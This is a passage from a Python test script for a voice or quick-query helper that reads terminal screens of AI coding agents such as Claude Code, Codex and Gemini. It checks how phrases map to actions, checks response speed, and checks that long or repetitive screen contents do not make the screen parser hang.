for said in LEFT + ORDINARY:
    got = a.quick(plain(said), None)
    if got or said in LEFT:
        check(f"left alone: {said}", got is None, got)
for said, name, want in (("what is it asking me", "claude_bash", "state"), ("is it done", "codex_ready", "state"), ("what did it say", "gemini_ready", "read"), ("tell me when it's finished", "claude_working", "watch"), ("what is claude code doing", "claude_ready", "state"), ("is codex done", "claude_ready", None), ("stop it", "claude_working", None)):
    got = a.quick(plain(said), front(name))
    check(f"in front {name}: {said}", (got and got["act"]) == want, got)
slow, w = 0, front("claude_nested")
w.term.lines = ["● " + "a… (1s " * 40] * 80 + w.term.lines
for said in ("what is it asking me", "tell me when it's finished"):
    best = 9
    for _ in range(3):
        t = time.perf_counter(); a.quick(said, w); best = min(best, time.perf_counter() - t)
    slow = max(slow, best)
check("quick is quick, also with a full terminal in front", slow < .004, slow)
for rows in (["─" * 300] * 80, ["✽ " + "… " * 150] * 80, ["❯ 1. " + "x " * 140] * 80, [" " * 299 + "x"] * 80, ["esc to interrupt " * 17] * 80):
    t = time.perf_counter(); scr.look(rows, "✳ claude code"); took = time.perf_counter() - t
    check("no screen makes it hang", took < .2, took)
check("what the bar shows", a.told(dict(act="tell", who="Codex")) == "Told Codex" and a.told({}) == "Looked at the agent")
a.close()
print(f"\n{len(failed)} failed: {failed}" if failed else "\nall well")
sys.exit(1 if failed else 0)
